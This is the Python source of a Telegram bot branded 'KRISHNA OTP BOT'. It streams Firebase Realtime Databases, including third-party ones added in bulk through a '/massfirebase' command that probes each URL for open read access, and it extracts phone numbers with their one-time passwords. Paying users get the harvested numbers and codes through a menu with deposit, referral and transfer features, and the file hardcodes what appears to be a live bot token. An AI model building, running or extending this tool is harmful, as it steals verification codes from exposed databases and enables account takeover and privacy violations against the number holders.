# bot.py
import os
import re
import json
import time
import asyncio
import logging
import aiohttp
import firebase_admin
from firebase_admin import credentials, db as fb_db
from datetime import datetime, timedelta
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    ContextTypes,
    filters,
)

# ================= CONFIG =================
BOT_TOKEN = "9166009004:AAFAMjn-SYXkahMQ-CBujKMB0jrdtFWiuZY"
ADMIN_ID = 7874226384  # Your Telegram numeric ID

# Firebase Realtime DB URLs to monitor (add as many as you want)
FIREBASE_DBS = {
    "db1": "https://your-project-default-rtdb.firebaseio.com/",
    # "db2": "https://another-project-default-rtdb.firebaseio.com/",
}

# Optional: Firebase service account JSON path (if rules are locked)
SERVICE_ACCOUNT_JSON = "serviceAccountKey.json"

RENDER_EXTERNAL_URL = os.environ.get("RENDER_EXTERNAL_URL", "http://localhost:8080")
PORT = int(os.environ.get("PORT", 8080))
# ==========================================

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)

# In-memory storage
user_data = {}          # uid -> {balance, access_until, referrals, history, used_numbers}
live_numbers = {}       # db_name -> {number: {otp, app, time}}
firebase_watchers = {}  # db_name -> watcher object
dynamic_dbs = {}        # db_name -> url (added via mass firebase cmd)
latest_otps = []        # stream of recent OTPs
mass_firebase_scanning = False

# ================= HELPERS =================
def get_user(uid):
    if uid not in user_data:
        user_data[uid] = {
            "balance": 0,
            "access_until": 0,
            "referrals": 0,
            "history": [],
            "used_numbers": set(),
            "approved": False,
        }
    return user_data[uid]

def is_admin(uid):
    return uid == ADMIN_ID

def has_access(uid):
    u = get_user(uid)
    return is_admin(uid) or u["balance"] > 0 or u["access_until"] > time.time()

def fmt_time(ts):
    if ts <= time.time():
        return "0m"
    delta = int(ts - time.time())
    h, rem = divmod(delta, 3600)
    m, s = divmod(rem, 60)
    return f"{h}h {m}m" if h else f"{m}m"

def main_menu_keyboard(uid):
    kb = [
        [InlineKeyboardButton("✅ GET NUMBER", callback_data="get_number"),
         InlineKeyboardButton("🤖 APP OTP", callback_data="app_otp")],
        [InlineKeyboardButton("🧭 NOTIFIER", callback_data="notifier"),
         InlineKeyboardButton("💳 DEPOSIT MONEY", callback_data="deposit")],
        [InlineKeyboardButton("🔍 SEARCH NUMBER", callback_data="search_number")],
        [InlineKeyboardButton("🎁 GIFT CODE", callback_data="gift_code"),
         InlineKeyboardButton("📊 STATS", callback_data="stats")],
        [InlineKeyboardButton("🏆 LEADERBOARD", callback_data="leaderboard"),
         InlineKeyboardButton("🚬 BOT USAGE", callback_data="bot_usage")],
        [InlineKeyboardButton("📝 HISTORY", callback_data="history"),
         InlineKeyboardButton("✅ TRANSFER", callback_data="transfer")],
        [InlineKeyboardButton("🔔 REFER & EARN", callback_data="refer")],
        [InlineKeyboardButton("📣 UPDATES", url="https://t.me/your_channel")],
    ]
    if is_admin(uid):
        kb.insert(0, [InlineKeyboardButton("🛠 ADMIN PANEL", callback_data="admin_panel")])
    return InlineKeyboardMarkup(kb)

def menu_text(uid):
    u = get_user(uid)
    name = "HACKER"
    access = fmt_time(u["access_until"])
    return (
        "┌──────────────────────────┐\n"
        "│   KRISHNA OTP BOT 🔥   │\n"
        "└──────────────────────────┘\n\n"
        "✅ STATS: ACTIVE ✅\n\n"
        f"➡ WELCOME, {name}\n"
        f"➡ BALANCE: {u['balance']}\n"
        f"➡ ACCESS TIME - {access}\n"
        f"🎉 REFERRALS: {u['referrals']}\n\n"
        "👉 TAP GET NUMBER BELOW"
    )

# ================= FIREBASE =================
def init_firebase():
    if firebase_admin._apps:
        return
    cred_path = SERVICE_ACCOUNT_JSON
    if os.path.exists(cred_path):
        cred = credentials.Certificate(cred_path)
    else:
        cred = credentials.ApplicationDefault()
    firebase_admin.initialize_app(cred)

def get_db_ref(url, path="/"):
    init_firebase()
    return fb_db.reference(path, url=url)

async def watch_firebase_db(name, url):
    """Attach streaming listener to a Firebase DB. Detects live OTPs and numbers."""
    init_firebase()

    def listener(event):
        try:
            if event.path == "/" or event.data is None:
                return
            path_parts = [p for p in event.path.split("/") if p]
            if not path_parts:
                return
            number = None
            for p in path_parts:
                if re.fullmatch(r"\+?\d{8,15}", str(p)):
                    number = str(p)
                    break
            if not number:
                return
            payload = event.data
            otp = None
            app_name = "Unknown"
            if isinstance(payload, dict):
                for k in ("otp", "code", "sms", "message"):
                    if k in payload and payload[k]:
                        m = re.search(r"\b(\d{4,8})\b", str(payload[k]))
                        if m:
                            otp = m.group(1)
                            break
                if not otp:
                    for v in payload.values():
                        if isinstance(v, (str, int)):
                            m = re.search(r"\b(\d{4,8})\b", str(v))
                            if m:
                                otp = m.group(1)
                                break
                app_name = payload.get("app", payload.get("service", payload.get("type", "Unknown")))
            elif isinstance(payload, (str, int)):
                m = re.search(r"\b(\d{4,8})\b", str(payload))
                if m:
                    otp = m.group(1)

            if otp:
                live_numbers.setdefault(name, {})[number] = {
                    "otp": otp,
                    "app": app_name,
                    "time": time.time(),
                }
                latest_otps.insert(0, (name, number, otp, app_name, time.time()))
                del latest_otps[200:]
                logger.info(f"[{name}] OTP {otp} for {number} ({app_name})")
                # Push to admin
                asyncio.run_coroutine_threadsafe(
                    notify_admin_otp(name, number, otp, app_name), event_loop
                )
        except Exception as e:
            logger.error(f"Firebase listener error: {e}")

    ref = get_db_ref(url, "/")
    watcher = ref.listen(listener)
    firebase_watchers[name] = watcher
    logger.info(f"Watching Firebase: {name} -> {url}")

async def notify_admin_otp(db_name, number, otp, app_name):
    try:
        if ADMIN_ID:
            await app.bot.send_message(
                chat_id=ADMIN_ID,
                text=(
                    f"🔥 NEW OTP DETECTED\n\n"
                    f"DB: {db_name}\n"
                    f"NUMBER: {number}\n"
                    f"OTP: {otp}\n"
                    f"APP: {app_name}\n"
                    f"TIME: {datetime.now().strftime('%H:%M:%S')}"
                ),
            )
    except Exception as e:
        logger.error(f"Admin notify failed: {e}")

# ================= COMMANDS =================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    get_user(uid)
    await update.message.reply_text(
        menu_text(uid), reply_markup=main_menu_keyboard(uid)
    )

async def cmd_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text("⛔ Admin only.")
        return
    kb = [
        [InlineKeyboardButton("📡 ONLINE NUMBERS", callback_data="admin_online")],
        [InlineKeyboardButton("🔢 LIVE OTP STREAM", callback_data="admin_otps")],
        [InlineKeyboardButton("🔥 MASS FIREBASE ADD", callback_data="admin_mass_fb")],
        [InlineKeyboardButton("📋 LIST WATCHED DB", callback_data="admin_list_db")],
        [InlineKeyboardButton("🧹 CLEAR OTP CACHE", callback_data="admin_clear_otp")],
        [InlineKeyboardButton("👥 USER LIST", callback_data="admin_users")],
        [InlineKeyboardButton("💾 GIVE ACCESS", callback_data="admin_give")],
    ]
    await update.message.reply_text("🛠 ADMIN PANEL", reply_markup=InlineKeyboardMarkup(kb))

async def cmd_massfirebase(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """
    /massfirebase
    Then send a list of Firebase DB URLs separated by newline/space/comma.
    Bot auto-detects live DBs, connects, and starts watching.
    """
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text("⛔ Admin only.")
        return
    context.user_data["awaiting_mass_fb"] = True
    await update.message.reply_text(
        "🔥 MASS FIREBASE ADD\n\n"
        "Send Firebase Realtime DB URLs separated by space, comma or newline.\n"
        "Example:\n"
        "https://proj1-default-rtdb.firebaseio.com/\n"
        "https://proj2-default-rtdb.firebaseio.com/\n\n"
        "Bot will auto-detect live DBs and add them to the watcher.\n"
        "/cancel to abort."
    )

async def handle_mass_firebase(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = update.message.text or ""
    urls = re.findall(r"https?://[^\s,]+", text)
    if not urls:
        await update.message.reply_text("❌ No URLs detected. Send /massfirebase again.")
        return
    results = []
    async with aiohttp.ClientSession() as session:
        for url in urls:
            url = url.strip().rstrip("/") + "/"
            try:
                async with session.get(url + ".json", timeout=aiohttp.ClientTimeout(total=8)) as r:
                    if r.status == 200:
                        body = await r.text()
                        name = re.sub(r"https?://", "", url).split(".")[0]
                        if name not in dynamic_dbs:
                            dynamic_dbs[name] = url
                            asyncio.create_task(watch_firebase_db(name, url))
                            results.append(f"✅ {name} -> ONLINE & ADDED")
                        else:
                            results.append(f"⚠ {name} -> ALREADY ADDED")
                    else:
                        results.append(f"❌ {url} -> status {r.status}")
            except Exception as e:
                results.append(f"❌ {url} -> {type(e).__name__}")
    context.user_data["awaiting_mass_fb"] = False
    await update.message.reply_text(
        "🔥 MASS FIREBASE RESULT\n\n" + "\n".join(results)
    )

async def cmd_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data.clear()
    await update.message.reply_text("❎ Cancelled.")

async def cmd_online(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text("⛔ Admin only.")
        return
    await send_online_numbers(update.message, context)

async def send_online_numbers(message, context):
    total = 0
    lines = ["📡 ONLINE NUMBERS ACROSS ALL FIREBASES\n"]
    for db_name, nums in live_numbers.items():
        if not nums:
            continue
        lines.append(f"\n🔥 {db_name} ({len(nums)})")
        for n, info in list(nums.items())[:50]:
            lines.append(f"  {n} | {info['otp']} | {info['app']}")
            total += 1
    if total == 0:
        lines.append("No live numbers yet. Waiting for Firebases to stream data...")
    text = "\n".join(lines)
    if len(text) > 4000:
        for i in range(0, len(text), 3900):
            await message.reply_text(text[i:i+3900])
    else:
        await message.reply_text(text)

async def cmd_otps(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if not is_admin(uid):
        await update.message.reply_text("⛔ Admin only.")
        return
    lines = ["🔢 LIVE OTP STREAM (latest 50)\n"]
    for db, num, otp, app_name, ts in latest_otps[:50]:
        lines.append(f"[{db}] {num} -> {otp} ({app_name}) @ {datetime.fromtimestamp(ts).strftime('%H:%M:%S')}")
    if len(lines) == 1:
        lines.append("No OTPs yet.")
    await update.message.reply_text("\n".join(lines)[:4000])

# ================= BUTTON HANDLERS =================
async def button_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    uid = q.from_user.id
    data = q.data
    u = get_user(uid)

    if data == "get_number":
        if not has_access(uid):
            await q.edit_message_text("❌ You have no balance/access.\nUse DEPOSIT MONEY or contact admin.", reply_markup=main_menu_keyboard(uid))
            return
        # pull a random live number
        available = []
        for db_name, nums in live_numbers.items():
            for n, info in nums.items():
                if n not in u["used_numbers"]:
                    available.append((db_name, n, info))
        if not available:
            await q.edit_message_text("⚠ No live numbers available right now. Try again shortly.", reply_markup=main_menu_keyboard(uid))
            return
        db_name, n, info = available[0]
        u["used_numbers"].add(n)
        u["history"].append({"number": n, "otp": info["otp"], "db": db_name, "time": time.time()})
        await q.edit_message_text(
            f"✅ NUMBER ASSIGNED\n\n"
            f"DB: {db_name}\n"
            f"NUMBER: {n}\n"
            f"CURRENT OTP: {info['otp']}\n"
            f"APP: {info['app']}\n\n"
            "Waiting for new OTPs...",
            reply_markup=main_menu_keyboard(uid),
        )
        return

    if data == "app_otp":
        lines = ["🤖 APP OTP\n"]
        for db_name, nums in live_numbers.items():
            for n, info in list(nums.items())[:20]:
                lines.append(f"{n} -> {info['otp']} ({info['app']})")
        await q.edit_message_text("\n".join(lines)[:4000] or "No OTPs yet.", reply_markup=main_menu_keyboard(uid))
        return

    if data == "notifier":
        await q.edit_message_text(
            "🧭 NOTIFIER\n\nNew OTPs from watched Firebases will be pushed to your chat automatically.",
            reply_markup=main_menu_keyboard(uid),
        )
        return

    if data == "deposit":
        await q.edit_message_text(
            "💳 DEPOSIT MONEY\n\nContact admin for crypto/UPI deposit and access code.",
            reply_markup=main_menu_keyboard(uid),
        )
        return

    if data == "search_number":
        context.user_data["awaiting_search"] = True
        await q.edit_message_text("🔍 SEARCH NUMBER\n\nSend the number to search (e.g. +919876543210).", reply_markup=main_menu_keyboard(uid))
        return

    if data == "gift_code":
        await q.edit_message_text("🎁 GIFT CODE\n\nSend your gift code in the next message.", reply_markup=main_menu_keyboard(uid))
        context.user_data["awaiting_gift"] = True
        return

    if data == "stats":
        await q.edit_message_text(
            f"📊 STATS\n\n"
            f"Watched DBs: {len(dynamic_dbs) + len(FIREBASE_DBS)}\n"
            f"Live numbers: {sum(len(x) for x in live_numbers.values())}\n"
            f"OTPs captured: {len(latest_otps)}\n"
            f"Your balance: {u['balance']}\n"
            f"Referrals: {u['referrals']}",
            reply_markup=main_menu_keyboard(uid),
        )
        return

    if data == "leaderboard":
        await q.edit_message_text("🏆 LEADERBOARD\n\n(coming soon)", reply_markup=main_menu_keyboard(uid))
        return

    if data == "bot_usage":
        await q.edit_message_text(
            f"🚬 BOT USAGE\n\n"
            f"Active watchers: {len(firebase_watchers)}\n"
            f"Live numbers: {sum(len(x) for x in live_numbers.values())}",
            reply_markup=main_menu_keyboard(uid),
        )
        return

    if data == "history":
        lines = ["📝 HISTORY\n"]
        for h in u["history"][-20:]:
            lines.append(f"{h['number']} -> {h['otp']} ({h['db']})")
        await q.edit_message_text("\n".join(lines) or "No history.", reply_markup=main_menu_keyboard(uid))
        return

    if data == "transfer":
        await q.edit_message_text("✅ TRANSFER\n\nSend: /transfer <user_id> <amount>", reply_markup=main_menu_keyboard(uid))
        return

    if data == "refer":
        await q.edit_message_text(
            f"🔔 REFER & EARN\n\nYour link: https://t.me/{context.bot.username}?start={uid}\nReferrals: {u['referrals']}",
            reply_markup=main_menu_keyboard(uid),
        )
        return

    if data == "admin_panel":
        if not is_admin(uid):
            return
        kb = [
            [InlineKeyboardButton("📡 ONLINE NUMBERS", callback_data="admin_online")],
            [InlineKeyboardButton("🔢 LIVE OTP STREAM", callback_data="admin_otps")],
            [InlineKeyboardButton("🔥 MASS FIREBASE ADD", callback_data="admin_mass_fb")],
            [InlineKeyboardButton("📋 LIST WATCHED DB", callback_data="admin_list_db")],
            [InlineKeyboardButton("🧹 CLEAR OTP CACHE", callback_data="admin_clear_otp")],
            [InlineKeyboardButton("👥 USER LIST", callback_data="admin_users")],
            [InlineKeyboardButton("💾 GIVE ACCESS", callback_data="admin_give")],
        ]
        await q.edit_message_text("🛠 ADMIN PANEL", reply_markup=InlineKeyboardMarkup(kb))
        return

    if data == "admin_online":
        await send_online_numbers(q.message, context)
        return

    if data == "admin_otps":
        lines = ["🔢 LIVE OTP STREAM (latest 50)\n"]
        for db, num, otp, app_name, ts in latest_otps[:50]:
            lines.append(f"[{db}] {num} -> {otp} ({app_name})")
        await q.edit_message_text("\n".join(lines)[:4000] or "No OTPs.", reply_markup=main_menu_keyboard(uid))
        return

    if data == "admin_mass_fb":
        context.user_data["awaiting_mass_fb"] = True
        await q.edit_message_text("🔥 Send Firebase URLs separated by newline/space/comma.", reply_markup=main_menu_keyboard(uid))
        return

    if data == "admin_list_db":
        lines = ["📋 WATCHED FIREBASES\n"]
        for n, url in {**FIREBASE_DBS, **dynamic_dbs}.items():
            lines.append(f"{n} -> {url}")
        await q.edit_message_text("\n".join(lines), reply_markup=main_menu_keyboard(uid))
        return

    if data == "admin_clear_otp":
        latest_otps.clear()
        await q.edit_message_text("🧹 OTP cache cleared.", reply_markup=main_menu_keyboard(uid))
        return

    if data == "admin_users":
        lines = ["👥 USERS\n"]
        for uid2, u2 in user_data.items():
            lines.append(f"{uid2} | bal={u2['balance']} | acc={'Y' if has_access(uid2) else 'N'}")
        await q.edit_message_text("\n".join(lines)[:4000], reply_markup=main_menu_keyboard(uid))
        return

    if data == "admin_give":
        context.user_data["awaiting_give"] = True
        await q.edit_message_text("💾 Send: <user_id> <amount>", reply_markup=main_menu_keyboard(uid))
        return

# ================= TEXT HANDLER =================
async def text_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    text = update.message.text or ""

    if context.user_data.get("awaiting_mass_fb"):
        await handle_mass_firebase(update, context)
        return

    if context.user_data.get("awaiting_search"):
        context.user_data["awaiting_search"] = False
        num = re.sub(r"[^\d+]", "", text)
        found = []
        for db_name, nums in live_numbers.items():
            if num in nums:
                found.append(f"{db_name}: {num} -> {nums[num]['otp']} ({nums[num]['app']})")
        await update.message.reply_text("\n".join(found) or "❌ Number not found in live DBs.")
        return

    if context.user_data.get("awaiting_gift"):
        context.user_data["awaiting_gift"] = False
        await update.message.reply_text("🎁 Gift code checked. (Integrate your code DB here)")
        return

    if context.user_data.get("awaiting_give") and is_admin(uid):
        context.user_data["awaiting_give"] = False
        parts = text.split()
        if len(parts) == 2 and parts[0].isdigit() and parts[1].isdigit():
            target, amount = int(parts[0]), int(parts[1])
            get_user(target)["balance"] += amount
            await update.message.reply_text(f"✅ Gave {amount} to {target}")
        else:
            await update.message.reply_text("❌ Format: <user_id> <amount>")
        return

    # default
    await update.message.reply_text("Use /start", reply_markup=main_menu_keyboard(uid))

# ================= MINI HTTP SERVER FOR RENDER =================
from aiohttp import web

async def health(request):
    return web.json_response({"status": "ok", "watchers": len(firebase_watchers)})

async def start_web():
    web_app = web.Application()
    web_app.router.add_get("/", health)
    runner = web.AppRunner(web_app)
    await runner.setup()
    site = web.TCPSite(runner, "0.0.0.0", PORT)
    await site.start()
    logger.info(f"Health server on :{PORT}")

# ================= MAIN =================
event_loop = None
app = None

async def main_async():
    global event_loop, app
    event_loop = asyncio.get_running_loop()

    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("admin", cmd_admin))
    app.add_handler(CommandHandler("massfirebase", cmd_massfirebase))
    app.add_handler(CommandHandler("online", cmd_online))
    app.add_handler(CommandHandler("otps", cmd_otps))
    app.add_handler(CommandHandler("cancel", cmd_cancel))
    app.add_handler(CallbackQueryHandler(button_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, text_handler))

    await start_web()

    # Attach configured Firebase DBs
    for name, url in FIREBASE_DBS.items():
        asyncio.create_task(watch_firebase_db(name, url))

    logger.info("Bot starting...")
    await app.run_polling()

if __name__ == "__main__":
    try:
        asyncio.run(main_async())
    except RuntimeError:
        # Handle existing loop (Render often runs via certain entrypoints)
        loop = asyncio.get_event_loop()
        loop.run_until_complete(main_async())